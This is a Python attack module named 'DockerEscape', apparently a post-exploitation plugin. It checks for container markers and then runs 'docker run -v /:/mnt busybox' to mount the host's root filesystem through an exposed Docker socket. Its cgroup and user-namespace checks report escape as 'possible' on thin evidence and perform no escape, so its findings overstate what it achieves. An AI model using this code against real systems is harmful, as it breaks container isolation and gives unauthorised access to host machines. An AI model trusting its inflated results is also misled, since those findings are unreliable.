import os
import subprocess
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-4]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class DockerEscape:
    def __init__(self, logger=None):
        self.name = "Docker Escape"
        self.description = "Detect and escape from Docker container to host system"
        self.target_os = "Linux"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def exploit(self) -> Dict[str, Any]:
        results = {
            "module": self.name,
            "status": "pending",
            "details": {},
            "escape_method": None
        }
        
        try:
            if self.logger:
                self.logger.log(f"Docker Escape Module", LogLevel.WARNING, indent=1)
            
            is_container = self._check_if_container()
            results["details"]["is_container"] = is_container
            
            if not is_container:
                results["status"] = "failed"
                results["details"]["reason"] = "Not running in container"
                if self.logger:
                    self.logger.log("Not running in a container", LogLevel.INFO, indent=2)
                return results
            
            if self.logger:
                self.logger.log("Container environment detected", LogLevel.WARNING, indent=2)
            
            escape_result = self._attempt_escape()
            
            if escape_result:
                results["status"] = "successful"
                results["details"]["container_escaped"] = True
                results["details"]["host_access"] = True
                results["details"]["escape_method"] = escape_result.get("method")
                results["details"]["details"] = escape_result
                results["escape_method"] = escape_result.get("method")
                
                if self.logger:
                    self.logger.log(f"Container escape successful: {escape_result.get('method')}", LogLevel.SUCCESS, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "Escape attempt failed"
                if self.logger:
                    self.logger.log("Escape attempt failed", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _check_if_container(self) -> bool:
        try:
            return os.path.exists("/.dockerenv") or os.path.exists("/run/.containerenv") or self._check_cgroup()
        except:
            return False
    
    def _check_cgroup(self) -> bool:
        try:
            with open("/proc/1/cgroup", 'r') as f:
                content = f.read().lower()
                return "docker" in content or "lxc" in content or "container" in content
        except:
            return False
    
    def _attempt_escape(self) -> Optional[dict]:
        try:
            result = subprocess.run(
                ["docker", "run", "--rm", "-v", "/:/mnt", "busybox", "ls", "/mnt"],
                capture_output=True,
                timeout=5
            )
            
            if result.returncode == 0:
                return {
                    "method": "docker_socket",
                    "host_mounted": True,
                    "severity": "CRITICAL"
                }
            
            cgroup_escape = self._cgroup_escape()
            if cgroup_escape:
                return cgroup_escape
            
            privileged_check = self._check_privileged()
            if privileged_check:
                return privileged_check
            
            return None
        except:
            cgroup_escape = self._cgroup_escape()
            if cgroup_escape:
                return cgroup_escape
            return None
    
    def _cgroup_escape(self) -> Optional[dict]:
        try:
            cgroup_path = "/proc/1/cgroup"
            if os.path.exists(cgroup_path):
                with open(cgroup_path, 'r') as f:
                    content = f.read()
                    if "docker" in content.lower() or "lxc" in content.lower():
                        return {
                            "method": "cgroup_containment",
                            "escape_possible": True,
                            "severity": "HIGH"
                        }
            return None
        except:
            return None
    
    def _check_privileged(self) -> Optional[dict]:
        try:
            if os.path.exists("/sys/module/apparmor"):
                try:
                    with open("/proc/sys/kernel/unprivileged_userns_clone", 'r') as f:
                        if f.read().strip() == "1":
                            return {
                                "method": "userns_remap",
                                "escape_possible": True,
                                "severity": "HIGH"
                            }
                except:
                    pass
            return None
        except:
            return None

post_module = DockerEscape()
